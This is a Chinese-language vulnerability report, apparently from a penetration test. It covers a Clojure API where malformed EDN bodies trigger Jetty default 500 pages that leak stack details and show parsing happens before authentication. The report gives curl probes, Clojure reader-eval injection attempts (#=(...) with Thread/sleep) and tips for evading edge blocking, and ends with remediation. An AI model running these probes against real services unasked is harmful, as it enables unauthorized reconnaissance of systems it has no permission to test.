# Clojure EDN action 端点畸形请求 → Jetty 500 默认错误页信息泄露

## 一、结论
`/api/v1/{brand,checkout,account,reload}/action` 在 `Content-Type: application/edn` + 畸形 EDN 时返回 Jetty 默认 500 页，匿名泄露：后端语言（Clojure）、异常类（java.lang.IllegalArgumentException / clojure.lang.Symbol）、容器实现（org.eclipse.jetty.servlet.ServletHandler$Default404Servlet-<hash>）与请求 URI 回显。
同时证明 EDN **解析/transform 发生在鉴权之前**：畸形体在未认证状态就抛异常，结构合法体才返回 `{:error :unauthorized}`。
未泄露：堆栈帧、源码路径、配置、版本号、凭据、业务数据。定级 low，价值在侦察面。

## 二、复现（全部匿名，零 Cookie）

### 1) 主判据
```bash
curl -sS -i -X POST 'https://TARGET/api/v1/reload/action' \
  -H 'Content-Type: application/edn' \
  -H 'Accept: application/edn' \
  --data-binary 'x{y'
```
命中响应（原样）：
```
HTTP/1.1 500
Content-Type: text/html;charset=ISO-8859-1

<title>Error 500 java.lang.IllegalArgumentException: Don&apos;t know how to create ISeq from: clojure.lang.Symbol</title>
<tr><th>SERVLET:</th><td>org.eclipse.jetty.servlet.ServletHandler$Default404Servlet-444aa2b4</td></tr>
```
判据三合一：HTTP 500 + `IllegalArgumentException`/`ISeq` + `Default404Servlet`。

### 2) 四端点同缺陷
```bash
for ep in brand checkout account reload; do
  printf '%s ' "$ep"
  curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
    -X POST "https://TARGET/api/v1/$ep/action" \
    -H 'Content-Type: application/edn' --data-binary 'x{y'
done
```
实测：`brand 500 837B` / `checkout 500 840B` / `account 500 839B` / `reload 500 838B`。

### 3) 解析先于鉴权
```bash
# 解析/transform 阶段炸
curl -sS -X POST 'https://TARGET/api/v1/reload/action' \
  -H 'Content-Type: application/edn' --data-binary '[:reload/get]'
# HTTP/1.1 500  745B
# java.lang.IllegalArgumentException: Vector arg to map conj must be a pair

# 结构合法 → 才走到鉴权
curl -sS -X POST 'https://TARGET/api/v1/reload/action' \
  -H 'Content-Type: application/edn' --data-binary '{:reload/get 1}'
# HTTP/1.1 200  {:error :unauthorized}
```

### 4) Content-Type 差分
```bash
curl -sS -X POST 'https://TARGET/api/v1/reload/action' -H 'Content-Type: text/plain'     --data-binary '#=(+ 1 2)'  # 200 {:error :unauthorized}
curl -sS -X POST 'https://TARGET/api/v1/reload/action' -H 'Content-Type: application/json' --data-binary '#=(+ 1 2)' # 400 Malformed JSON in request body.
```

### 5) 利用边界（本轮实测，链不成立）
| 请求体 | 结果 | 判定 |
|---|---|---|
| `#=(+ 1 2)` 投 4 端点 | 500 `No dispatch macro for: =` | clojure.edn 读器，读阶段不求值 |
| `#=(do (Thread/sleep 4000) (throw ...))` | 同上报错，无延时 | 确认未求值 |
| `#foo/bar 1` | 500 `No reader function for tag foo/bar` | 无自定义 reader 可滥用 |
| `#inst "not-a-date"` / `#uuid "x"` | 500 `Unrecognized date/time syntax` / `Invalid UUID string: x` | 仅回显输入，HTML 实体转义（`&apos;`） |
| `{:reload/get 1}`（合法体） | 200 `{:error :unauthorized}` | 动作分发在鉴权之后 |

读器类型判据：`clojure.core/read-string` 在 `*read-eval*=false` 报 `EvalReader not allowed when *read-eval* is false.`，为 true 则直接求值；只有 `clojure.edn` 读器才报 `No dispatch macro for: =`。据此确认服务端为 EDN 专用读器。

## 三、失败排查
- 200 而非 500：该端点不走 EDN 分支（Content-Type 未生效/前置网关归一化）→ 换端点换 body。
- 403 + challenge HTML：边缘拦截，退避 12–15s 重试或换出口；别把拦截页当目标响应。
- 500 但无异常类名：自定义错误处理器已屏蔽 → 该面不可用。
- 全为 nginx/Apache 默认页：没打到应用，检查 Host/SNI 或 `--resolve`。

## 四、修复要点
统一 JSON 错误体，禁用 Jetty 默认错误页详细模式；鉴权前置于请求体解析；对 EDN 体做大小与嵌套深度限制。